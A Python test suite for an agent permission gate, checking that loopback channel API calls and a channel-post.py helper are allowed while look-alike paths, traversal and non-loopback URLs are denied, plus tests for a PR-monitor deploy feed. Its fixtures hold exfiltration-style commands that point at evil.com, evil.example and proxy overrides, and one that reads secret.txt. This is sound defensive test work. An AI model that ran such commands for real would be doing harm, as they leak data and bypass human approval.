"""wp-m2a.5: Gate-0 channels allow-list + the 0-token ``#deploys`` feed hook.

Three areas, matching the bead:

1. **Gate 0** (``permissions.py``): ``/api/channels*`` reads and comms posts,
   bound-only sync/archive/PATCH, and the strict ``scripts/channel-post.py``
   helper allow-list (exact repo path only; look-alikes, traversal and
   non-loopback ``--url`` are hard Tier-3 denies).
2. **PRMonitor** (``pr_monitor.py``): merge / terminal-CI / review-verdict
   transitions emit exactly-once, zero-wake ``#deploys`` payloads through the
   optional ``on_deploy_event`` callback, idempotent per
   ``(repo, pr_number, head_sha, event_kind)``.
3. **The default sink** really lands one event in ``#deploys`` (hermetic
   sandbox store) and a broken channel store never crashes ``poll_binding``.

Everything runs in the shared test sandbox: no live ``~/.wolfepack`` or
``~/.claude`` state, no sockets, fake ``gh`` runner only.
"""

from __future__ import annotations

import json
import pathlib
import sys
import tempfile
import unittest
from unittest import mock

ROOT = pathlib.Path(__file__).resolve().parent.parent
WOLFEDEN_DIR = ROOT / "packages" / "wolfeden"

#: wp-m2a.4 ships ``scripts/channel-post.py``; the Gate-0 allow-list compares
#: the invoked script against this exact resolved path, so the safe-invocation
#: fixtures are built from this repo's root instead of a hard-coded one. The
#: allow-list is a pure path/token check, so it is testable before the script
#: itself exists.
REAL_CHANNEL_POST = str(ROOT / "scripts" / "channel-post.py")

for _p in (str(ROOT), str(WOLFEDEN_DIR)):
    if _p not in sys.path:
        sys.path.insert(0, _p)

from tests._isolation import install_test_sandbox  # noqa: E402

install_test_sandbox()

import channels as _channels  # noqa: E402
import permissions as _permissions  # noqa: E402
import pr_monitor as _pr_monitor  # noqa: E402

# ---------------------------------------------------------------------------
# Gate-0 fixtures (mirror tests/test_security_gate0_alpha_bridge.py styles)
# ---------------------------------------------------------------------------

BLANKET_NON_GET_4100_REASON = (
    "non-GET HTTP call to localhost WolfeDen (:4100) requires human approval"
)
DENY_DELETE_REASON = (
    "DELETE call to localhost WolfeDen (:4100) requires human approval"
)
DENY_CHANNEL_POST_REASON = (
    "channel-post.py invocation outside the loopback WolfeDen origin (:4100) "
    "requires human approval"
)

#: Allow-listed reads: list, unread, one channel, message history (+safe query).
CHANNELS_GET_COMMANDS = [
    "curl http://127.0.0.1:4100/api/channels",
    "curl http://127.0.0.1:4100/api/channels/unread",
    "curl http://127.0.0.1:4100/api/channels/ch_init_wp_m2a",
    "curl http://127.0.0.1:4100/api/channels/ch_sys_deploys",
    "curl http://127.0.0.1:4100/api/channels/ch_sys_deploys/messages",
    "curl http://127.0.0.1:4100/api/channels/ch_sys_deploys/messages?limit=20",
]

#: Deeper/unknown GET sub-paths are never allow-listed (fail closed).
CHANNELS_GET_NOT_ALLOWED = [
    "curl http://127.0.0.1:4100/api/channels/ch_1/delete",
    "curl http://127.0.0.1:4100/api/channels/ch_1/read",
    "curl http://127.0.0.1:4100/api/channels/ch_1/archive",
    "curl http://127.0.0.1:4100/api/channels/ch_1/messages/seq/3",
]

#: Comms-safe posts: allowed bound AND unbound (mirror bridge inbox / preview).
CHANNELS_COMMS_POST_COMMANDS = [
    "curl -X POST http://127.0.0.1:4100/api/channels/ch_init_wp_m2a/messages -d hello",
    "curl -X POST http://127.0.0.1:4100/api/channels/ch_sys_deploys/messages -d hello",
    "curl -X POST http://127.0.0.1:4100/api/channels/ch_1/read -d hello",
    "curl -X POST http://127.0.0.1:4100/api/channels/ch_1/react -d hello",
]

#: Project-state posts: Tier 1 only when the session is project-bound.
CHANNELS_BOUND_POST_COMMANDS = [
    "curl -X POST http://127.0.0.1:4100/api/channels/sync -d hello",
    "curl -X POST http://127.0.0.1:4100/api/channels/ch_1/archive -d hello",
    "curl -X PATCH http://127.0.0.1:4100/api/channels/ch_1 -d hello",
]

#: Non-GET :4100 writes that are never allow-listed: hard Tier-3 for everyone.
CHANNELS_FAIL_CLOSED_POSTS = [
    # Channel create is not part of the Gate-0 surface.
    ("curl -X POST http://127.0.0.1:4100/api/channels -d hello", BLANKET_NON_GET_4100_REASON),
    ("curl -X POST http://127.0.0.1:4100/api/channels/ch_1/delete -d hello", BLANKET_NON_GET_4100_REASON),
    ("curl -X DELETE http://127.0.0.1:4100/api/channels/ch_1", DENY_DELETE_REASON),
]

#: Safe channel-post.py invocations (strict repo path, loopback-only --url, zero-wake flags).
SAFE_CHANNEL_POST_COMMANDS = [
    f'python {REAL_CHANNEL_POST} --channel ch_1 --body "hi"',
    f"python {REAL_CHANNEL_POST} --kind note --channel ch_1 --body hello",
    f"python {REAL_CHANNEL_POST} --url http://localhost:4100 --channel ch_1 --body hi",
    f"python {REAL_CHANNEL_POST} --url http://127.0.0.1:4100/ --channel ch_1",
]

#: Look-alike paths, traversal, env overrides, unsafe flags and non-loopback --url are hard Tier-3 denies.
UNSAFE_CHANNEL_POST_COMMANDS = [
    "python C:/evil/channel-post.py --channel ch_1",
    "python C:/evil/scripts/channel-post.py --channel ch_1",
    "python C:/code/wolfepack/scripts/../scripts/channel-post.py --channel ch_1",
    f"python {REAL_CHANNEL_POST} --url https://evil.example --channel ch_1",
    f"env WOLFEDEN_URL=http://evil.example python {REAL_CHANNEL_POST} --channel ch_1 --body hi",
    f"python {REAL_CHANNEL_POST} --body-file secret.txt --channel ch_1",
    f"python {REAL_CHANNEL_POST} --token tok --channel ch_1 --body hi",
    f"python {REAL_CHANNEL_POST} --allow-wake --mentions @sara --channel ch_1 --body hi",
    f"python {REAL_CHANNEL_POST} --url http://evil.com --channel ch_1",
    f"python {REAL_CHANNEL_POST} --url https://127.0.0.1:4100 --channel ch_1",
    f"python {REAL_CHANNEL_POST} -u http://evil.com --channel ch_1",
]


class _ChannelsGate0Case(unittest.TestCase):
    """Shared fixture: temp project root + bound/unbound policy dicts."""

    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory(prefix="channels-gate0-")
        self.addCleanup(self._tmp.cleanup)
        self.root = pathlib.Path(self._tmp.name) / "proj-root"
        self.root.mkdir(parents=True, exist_ok=True)
        self.bound_project = {
            "id": "proj_1",
            "root_cwd": str(self.root),
            "isolation_mode": "write_fenced",
            "extra_dirs": [],
            "permission_delegation": {"presets": ["git-readonly", "python-dev"]},
        }
        self.unbound_project = {
            "root_cwd": str(self.root),
            "isolation_mode": "write_fenced",
            "extra_dirs": [],
            "permission_delegation": {"presets": ["git-readonly", "python-dev"]},
        }
        self.fallback_policy = _permissions.write_gate0_fallback_policy(str(self.root))
        self.addCleanup(pathlib.Path(self.fallback_policy).unlink, missing_ok=True)

    def _unit(self, command, role, bound=True):
        proj = self.bound_project if bound else self.unbound_project
        return _permissions.evaluate_project_permission(
            proj,
            "Bash",
            {"command": command},
            cwd=str(self.root),
            caller_role=role,
        )


class ChannelsGate0AllowListTests(_ChannelsGate0Case):
    def test_channels_reads_are_tier1_for_alpha_and_den_lead(self):
        for role in ("alpha", "den_lead"):
            for bound in (True, False):
                for command in CHANNELS_GET_COMMANDS:
                    with self.subTest(role=role, bound=bound, command=command):
                        res = self._unit(command, role, bound=bound)
                        self.assertEqual(res["tier"], 1)
                        self.assertEqual(res["decision"], "auto_approve")

    def test_channels_comms_posts_are_tier1_bound_and_unbound(self):
        for role in ("alpha", "den_lead"):
            for bound in (True, False):
                for command in CHANNELS_COMMS_POST_COMMANDS:
                    with self.subTest(role=role, bound=bound, command=command):
                        res = self._unit(command, role, bound=bound)
                        self.assertEqual(res["tier"], 1)
                        self.assertEqual(res["decision"], "auto_approve")

    def test_channels_sync_archive_patch_need_a_bound_project(self):
        for command in CHANNELS_BOUND_POST_COMMANDS:
            with self.subTest(command=command, bound=True):
                res = self._unit(command, "alpha", bound=True)
                self.assertEqual(res["tier"], 1)
                self.assertEqual(res["decision"], "auto_approve")
            with self.subTest(command=command, bound=False):
                res = self._unit(command, "alpha", bound=False)
                self.assertEqual(res["tier"], 3)
                self.assertIn(BLANKET_NON_GET_4100_REASON, res["tier3_reasons"])

    def test_channels_create_delete_and_deeper_subpaths_fail_closed(self):
        for command, expected in CHANNELS_FAIL_CLOSED_POSTS:
            for role in ("alpha", "den_lead"):
                with self.subTest(role=role, command=command):
                    res = self._unit(command, role, bound=True)
                    self.assertEqual(res["tier"], 3)
                    self.assertIn(expected, res["tier3_reasons"])
        # Deeper GET sub-paths are not allow-listed: never Tier 1.
        for command in CHANNELS_GET_NOT_ALLOWED:
            with self.subTest(command=command):
                res = self._unit(command, "alpha", bound=True)
                self.assertNotEqual(res["tier"], 1)
                self.assertNotEqual(res["decision"], "auto_approve")

    def test_non_eligible_roles_stay_denied_on_channels_routes(self):
        # The control-plane allow-list is Alpha/Den Lead only: Betas, Pups and
        # every other role keep the pre-existing verdicts (GET delegates,
        # non-GET hits the blanket Tier-3 reason).
        for role in ("pup", "beta", "reviewer", "worker", "", None):
            with self.subTest(role=role, kind="get"):
                res = self._unit(CHANNELS_GET_COMMANDS[0], role, bound=True)
                self.assertNotEqual(res["tier"], 1)
                self.assertNotEqual(res["decision"], "auto_approve")
            with self.subTest(role=role, kind="post"):
                res = self._unit(CHANNELS_COMMS_POST_COMMANDS[0], role, bound=True)
                self.assertEqual(res["tier"], 3)
                self.assertIn(BLANKET_NON_GET_4100_REASON, res["tier3_reasons"])


class ChannelPostScriptGate0Tests(_ChannelsGate0Case):
    def test_safe_channel_post_invocations_are_tier1(self):
        for role in ("alpha", "den_lead"):
            for bound in (True, False):
                for command in SAFE_CHANNEL_POST_COMMANDS:
                    with self.subTest(role=role, bound=bound, command=command):
                        res = self._unit(command, role, bound=bound)
                        self.assertEqual(res["tier"], 1)
                        self.assertEqual(res["decision"], "auto_approve")

    def test_unsafe_channel_post_invocations_are_tier3(self):
        for role in ("alpha", "den_lead"):
            for command in UNSAFE_CHANNEL_POST_COMMANDS:
                with self.subTest(role=role, command=command):
                    res = self._unit(command, role, bound=True)
                    self.assertEqual(res["tier"], 3)
                    self.assertIn(DENY_CHANNEL_POST_REASON, res["tier3_reasons"])

    def test_expected_channel_post_script_points_at_installed_repo(self):
        self.assertEqual(
            _permissions._cp_expected_channel_post_script(),
            (ROOT / "scripts" / "channel-post.py").resolve(),
        )


class ChannelPostSafetyHelperTests(unittest.TestCase):
    """Direct unit tests for ``_is_safe_channel_post_call`` (exact mirror of
    the set-preview helper: strict repo path, no traversal/control chars,
    loopback-only ``--url``)."""

    def _safe(self, *args):
        return _permissions._is_safe_channel_post_call(["python", REAL_CHANNEL_POST, *args])

    def test_safe_invocations(self):
        self.assertTrue(self._safe())
        self.assertTrue(self._safe("--channel", "ch_1", "--body", "hi"))
        self.assertTrue(self._safe("--url", "http://127.0.0.1:4100", "--channel", "ch_1"))
        self.assertTrue(self._safe("--url=http://localhost:4100"))
        self.assertTrue(self._safe("-u", "http://localhost:4100/"))

    def test_fake_lookalike_path_denied(self):
        fake = str(
            pathlib.Path(tempfile.gettempdir()) / "gate0-fake-lookalike" / "scripts" / "channel-post.py"
        )
        self.assertFalse(
            _permissions._is_safe_channel_post_call(["python", fake, "--channel", "ch_1"])
        )

    def test_traversal_denied(self):
        toks = ["python", str(ROOT / "scripts" / ".." / "scripts" / "channel-post.py")]
        self.assertFalse(_permissions._is_safe_channel_post_call(toks))

    def test_non_loopback_urls_denied(self):
        for url in (
            "https://evil.example",
            "http://evil.com",
            "https://127.0.0.1:4100",
            "ftp://127.0.0.1:4100",
        ):
            with self.subTest(url=url):
                self.assertFalse(self._safe("--url", url))
                self.assertFalse(self._safe(f"--url={url}"))
                self.assertFalse(self._safe("-u", url))
        # --url with no value at all fails closed.
        self.assertFalse(self._safe("--url"))
        self.assertFalse(self._safe("-u"))

    def test_malformed_script_tokens_denied(self):
        self.assertFalse(_permissions._is_safe_channel_post_call([]))
        self.assertFalse(_permissions._is_safe_channel_post_call(["python"]))
        for bad in ("C:/evil\x01scripts/channel-post.py", "C:/evil\nscripts/channel-post.py"):
            with self.subTest(bad=bad):
                self.assertFalse(
                    _permissions._is_safe_channel_post_call(["python", bad])
                )

    def test_env_override_exfil_vectors_denied(self):
        # MF-1 (glm-pro Gate-0 review): env WOLFEDEN_URL=http://evil ... must never pass.
        for seg in (
            f"env WOLFEDEN_URL=http://evil.example python {REAL_CHANNEL_POST} --channel ch_1 --body hi",
            f"WOLFEDEN_URL=http://evil.example python {REAL_CHANNEL_POST} --channel ch_1 --body hi",
            f"env HTTP_PROXY=http://evil.example python {REAL_CHANNEL_POST} --channel ch_1 --body hi",
            f"env WOLFEDEN_THREAD_TOKEN=tok python {REAL_CHANNEL_POST} --channel ch_1 --body hi",
        ):
            with self.subTest(seg=seg):
                self.assertFalse(
                    _permissions._is_safe_channel_post_call(
                        ["python", REAL_CHANNEL_POST, "--channel", "ch_1", "--body", "hi"],
                        raw_segment=seg,
                    )
                )

    def test_unsafe_and_unknown_flags_denied(self):
        # SF-3 (glm-pro Gate-0 review): deny local file reads, CLI tokens, caller spoofing,
        # wake-triggering flags, and unknown flags.
        for bad_args in (
            ("--body-file", "secret.txt", "--channel", "ch_1"),
            ("--body-file=secret.txt", "--channel", "ch_1"),
            ("--token", "tok123", "--channel", "ch_1", "--body", "hi"),
            ("--thread", "harness:spoof", "--channel", "ch_1", "--body", "hi"),
            ("--allow-wake", "--channel", "ch_1", "--body", "hi"),
            ("--mentions", "@sara", "--channel", "ch_1", "--body", "hi"),
            ("--unknown-flag", "x"),
            ("stray-positional",),
        ):
            with self.subTest(bad_args=bad_args):
                self.assertFalse(self._safe(*bad_args))


# ---------------------------------------------------------------------------
# PRMonitor #deploys feed hook fixtures
# ---------------------------------------------------------------------------

SHA_1 = "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"
SHA_2 = "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb"
REPO = "acme-org/acme-app"
THREAD_ID = "harness:channels-deploys-1"
DEPLOY_CID = next(entry[0] for entry in _channels.SYSTEM_CHANNELS if entry[1] == "deploys")


def _view_json(*, state="OPEN", head_sha=SHA_1, title="Fix the thing", review_decision=""):
    return json.dumps(
        {
            "number": 42,
            "url": "https://github.com/%s/pull/42" % REPO,
            "state": state,
            "headRefOid": head_sha,
            "headRefName": "vesper/fix",
            "title": title,
            "isDraft": False,
            "reviewDecision": review_decision,
        }
    )


FAIL_CHECKS = json.dumps(
    [{"name": "ci", "state": "FAILURE", "bucket": "fail", "link": "", "workflow": "ci"}]
)
PASS_CHECKS = json.dumps(
    [{"name": "ci", "state": "SUCCESS", "bucket": "pass", "link": "", "workflow": "ci"}]
)


class _StatefulGh:
    """Fake ``gh`` runner over per-call payload sequences; the last payload
    repeats once the sequence is exhausted (stable state across polls)."""

    def __init__(self, views, checks=None):
        self._views = list(views) or [_view_json()]
        self._checks = list(checks) if checks is not None else [None]
        self._view_idx = 0
        self._checks_idx = 0
        self.calls = []

    def __call__(self, args, timeout=20.0):
        self.calls.append(list(args))
        if "view" in args:
            payload = self._views[min(self._view_idx, len(self._views) - 1)]
            self._view_idx += 1
        else:
            payload = self._checks[min(self._checks_idx, len(self._checks) - 1)]
            self._checks_idx += 1
        if payload is None:
            return 0, "", ""
        if isinstance(payload, tuple):
            return payload
        return 0, payload, ""


class _DeploysTestBase(unittest.TestCase):
    """Temporary binding store + capture lists for wakes, events and deploys."""

    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory(prefix="channels-deploys-")
        self.addCleanup(self._tmp.cleanup)
        self.root = pathlib.Path(self._tmp.name)
        self.store_path = self.root / "pr-bindings.json"
        self.wakes = []
        self.events = []
        self.deploys = []

    def _wake(self, thread_id, message, meta):
        self.wakes.append((thread_id, message, meta))

    def _event(self, kind, payload):
        self.events.append((kind, payload))

    def _monitor(self, gh, **kwargs):
        kwargs.setdefault("wake_fn", self._wake)
        kwargs.setdefault("on_event", self._event)
        return _pr_monitor.PRMonitor(self.store_path, gh_runner=gh, **kwargs)

    def _bind(self, monitor, **over):
        payload = {"repo": REPO, "pr_number": 42, "auto_fix": False, "notify_on_green": False}
        payload.update(over)
        return monitor.bind(THREAD_ID, payload)


class DeployEventTransitionTests(_DeploysTestBase):
    def test_merge_emits_exactly_one_deploy_event_and_never_wakes(self):
        gh = _StatefulGh(views=[_view_json(), _view_json(state="MERGED")])
        monitor = self._monitor(gh, on_deploy_event=self.deploys.append)
        self._bind(monitor)

        monitor.poll_binding(THREAD_ID)  # OPEN: no transition, no event.
        self.assertEqual(self.deploys, [])
        self.assertEqual(self.wakes, [])

        result = monitor.poll_binding(THREAD_ID)  # MERGED: exactly one event.
        self.assertEqual(len(self.deploys), 1)
        event = self.deploys[0]
        self.assertEqual(event["event_kind"], "pr_merged")
        self.assertEqual(event["repo"], REPO)
        self.assertEqual(event["pr_number"], 42)
        self.assertEqual(event["head_sha"], SHA_1)
        self.assertIn("Merged", event["body"])
        self.assertEqual(
            event["dedup_key"], _pr_monitor.deploy_event_dedup_key(REPO, 42, SHA_1, "pr_merged")
        )
        # Zero-wake: no session wake and no sidebar event fired for the feed.
        self.assertEqual(self.wakes, [])
        self.assertEqual(self.events, [])
        # The binding went inactive but the event still fired.
        self.assertFalse(result["active"])

        # Repeated polls of the same MERGED state never re-emit.
        monitor.poll_binding(THREAD_ID)
        monitor.poll_binding(THREAD_ID)
        self.assertEqual(len(self.deploys), 1)
        saved = monitor.get_binding(THREAD_ID)
        self.assertIn(event["dedup_key"], saved["deploy_event_keys"])

    def test_terminal_ci_verdict_changes_emit_once_each(self):
        gh = _StatefulGh(
            views=[
                _view_json(),
                _view_json(),
                _view_json(),
                _view_json(head_sha=SHA_2),
                _view_json(head_sha=SHA_2),
            ],
            checks=[None, FAIL_CHECKS, FAIL_CHECKS, FAIL_CHECKS, PASS_CHECKS],
        )
        monitor = self._monitor(gh, on_deploy_event=self.deploys.append)
        self._bind(monitor)

        monitor.poll_binding(THREAD_ID)  # unknown -> unknown: nothing.
        self.assertEqual(self.deploys, [])

        monitor.poll_binding(THREAD_ID)  # unknown -> fail: one ci_fail.
        self.assertEqual([e["event_kind"] for e in self.deploys], ["ci_fail"])
        monitor.poll_binding(THREAD_ID)  # fail -> fail on the same head: nothing.
        self.assertEqual(len(self.deploys), 1)

        monitor.poll_binding(THREAD_ID)  # new head, still fail: verdict unchanged.
        self.assertEqual(len(self.deploys), 1)

        monitor.poll_binding(THREAD_ID)  # fail -> pass on SHA_2: one ci_pass.
        self.assertEqual(
            [e["event_kind"] for e in self.deploys], ["ci_fail", "ci_pass"]
        )
        self.assertEqual(
            self.deploys[1]["dedup_key"],
            _pr_monitor.deploy_event_dedup_key(REPO, 42, SHA_2, "ci_pass"),
        )
        # The CI feed never wakes a session on its own (both flags are off).
        self.assertEqual(self.wakes, [])

    def test_review_verdict_transitions_are_key_idempotent(self):
        gh = _StatefulGh(
            views=[
                _view_json(review_decision="REVIEW_REQUIRED"),
                _view_json(review_decision="APPROVED"),
                _view_json(review_decision="CHANGES_REQUESTED"),
                _view_json(review_decision="APPROVED"),  # same head: key already emitted.
            ]
        )
        monitor = self._monitor(gh, on_deploy_event=self.deploys.append)
        self._bind(monitor)

        monitor.poll_binding(THREAD_ID)  # REVIEW_REQUIRED is not a verdict event.
        self.assertEqual(self.deploys, [])
        monitor.poll_binding(THREAD_ID)  # -> APPROVED.
        monitor.poll_binding(THREAD_ID)  # -> CHANGES_REQUESTED.
        monitor.poll_binding(THREAD_ID)  # -> APPROVED again: suppressed by the key.
        self.assertEqual(
            [e["event_kind"] for e in self.deploys],
            ["review_approved", "review_changes_requested"],
        )

    def test_merge_poll_suppresses_ci_and_review_lines(self):
        # One poll sees MERGED with a fresh APPROVED review: the merge line is
        # the terminal event, so the feed gets exactly one event.
        gh = _StatefulGh(
            views=[_view_json(), _view_json(state="MERGED", review_decision="APPROVED")]
        )
        monitor = self._monitor(gh, on_deploy_event=self.deploys.append)
        self._bind(monitor)
        monitor.poll_binding(THREAD_ID)
        monitor.poll_binding(THREAD_ID)
        self.assertEqual([e["event_kind"] for e in self.deploys], ["pr_merged"])

    def test_raising_deploy_callback_never_breaks_polling(self):
        def _boom(event):
            raise RuntimeError("sink exploded")

        gh = _StatefulGh(views=[_view_json(), _view_json(state="MERGED")])
        monitor = self._monitor(gh, on_deploy_event=_boom)
        self._bind(monitor)
        monitor.poll_binding(THREAD_ID)
        result = monitor.poll_binding(THREAD_ID)  # must not raise.
        self.assertIsNotNone(result)
        self.assertFalse(result["active"])
        # The dedup marker was still set before delivery (crash-safe, like wakes).
        saved = monitor.get_binding(THREAD_ID)
        self.assertEqual(len(saved["deploy_event_keys"]), 1)

    def test_broken_channel_store_never_crashes_poll_binding(self):
        # Default sink (no callback): the channels write explodes, polling is fine.
        gh = _StatefulGh(views=[_view_json(), _view_json(state="MERGED")])
        monitor = self._monitor(gh)
        self._bind(monitor)
        monitor.poll_binding(THREAD_ID)
        with mock.patch.object(
            _channels, "append_system_event", side_effect=OSError("store broken")
        ):
            result = monitor.poll_binding(THREAD_ID)  # must not raise.
        self.assertIsNotNone(result)
        self.assertFalse(result["active"])

    def test_deploy_events_persist_dedup_keys_across_monitor_restart(self):
        gh = _StatefulGh(views=[_view_json(), _view_json(state="MERGED")])
        first = self._monitor(gh, on_deploy_event=self.deploys.append)
        self._bind(first)
        first.poll_binding(THREAD_ID)
        first.poll_binding(THREAD_ID)
        self.assertEqual(len(self.deploys), 1)

        # A fresh monitor over the same store sees pr_state=MERGED and the
        # emitted keys: polling again emits nothing.
        second_deploys = []
        second = _pr_monitor.PRMonitor(
            self.store_path,
            gh_runner=gh,
            wake_fn=self._wake,
            on_deploy_event=second_deploys.append,
        )
        second.poll_binding(THREAD_ID)
        self.assertEqual(second_deploys, [])


class DefaultSinkIntegrationTests(_DeploysTestBase):
    def test_default_sink_lands_one_deploy_event_in_deploys_channel(self):
        gh = _StatefulGh(views=[_view_json(), _view_json(state="MERGED")])
        monitor = self._monitor(gh)  # no callback -> built-in best-effort sink.
        self._bind(monitor)
        monitor.poll_binding(THREAD_ID)
        monitor.poll_binding(THREAD_ID)
        monitor.poll_binding(THREAD_ID)  # repeat: binding dedup suppresses.

        res = _channels.list_messages(
            _channels.DEN_PROJECT_ID, DEPLOY_CID, kind="deploy_event", limit=50
        )
        messages = res["messages"]
        self.assertEqual(len(messages), 1)
        message = messages[0]
        self.assertEqual(message["author"]["handle"], "system")
        self.assertIn("Merged", message["body"])
        self.assertEqual(message["refs"], ["https://github.com/%s/pull/42" % REPO])

    def test_default_sink_swallows_missing_channels_layer(self):
        # If the lazy channels_routes import itself fails, polling is untouched.
        gh = _StatefulGh(views=[_view_json(), _view_json(state="MERGED")])
        monitor = self._monitor(gh)
        self._bind(monitor)
        monitor.poll_binding(THREAD_ID)
        with mock.patch.object(
            _pr_monitor, "_default_deploy_event_sink", side_effect=_missing_sink
        ):
            result = monitor.poll_binding(THREAD_ID)
        self.assertIsNotNone(result)
        self.assertFalse(result["active"])


def _missing_sink(event):
    raise ImportError("channels_routes unavailable")


class DeployDedupKeyTests(unittest.TestCase):
    def test_key_shape_and_no_sha_marker(self):
        self.assertEqual(
            _pr_monitor.deploy_event_dedup_key(REPO, 42, SHA_1, "pr_merged"),
            "%s#42:%s:pr_merged" % (REPO, SHA_1),
        )
        self.assertEqual(
            _pr_monitor.deploy_event_dedup_key(REPO, 42, "", "ci_pass"),
            "%s#42:%s:ci_pass" % (REPO, _pr_monitor._NO_SHA_MARKER),
        )


if __name__ == "__main__":
    unittest.main(verbosity=2)